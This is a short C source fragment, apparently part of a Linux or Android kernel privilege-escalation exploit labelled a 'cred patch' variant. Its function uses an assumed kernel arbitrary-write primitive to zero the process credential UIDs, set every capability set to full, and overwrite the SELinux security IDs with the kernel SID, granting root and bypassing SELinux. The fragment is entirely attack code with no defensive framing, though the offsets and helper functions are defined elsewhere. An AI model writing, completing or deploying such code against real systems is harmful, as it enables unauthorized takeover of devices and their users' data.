/* Variant: cred patch via kernel_write_data instead of pipe phys helper. */
#include <stdint.h>
extern int kernel_write_data(int, uintptr_t, const void *, unsigned long);
extern uint64_t pipe_read64(int, uintptr_t);
uint32_t want_osid = SELINUX_KERNEL_SID;
int p(int fd, uintptr_t cred) {
  uint64_t zero[4] = {0};
  uint64_t caps[5] = {CAP_FULL, CAP_FULL, CAP_FULL, CAP_FULL, CAP_FULL};
  kernel_write_data(fd, cred + CRED_UID_OFF, zero, sizeof(zero));
  kernel_write_data(fd, cred + CRED_CAPS_OFF, caps, sizeof(caps));
  uint64_t sec = pipe_read64(fd, cred + CRED_SECURITY_OFF);
  uint32_t pair[2] = {want_osid, SELINUX_KERNEL_SID};
  kernel_write_data(fd, sec + SELINUX_CRED_OSID_OFF, pair, sizeof(pair));
  return 1;
}
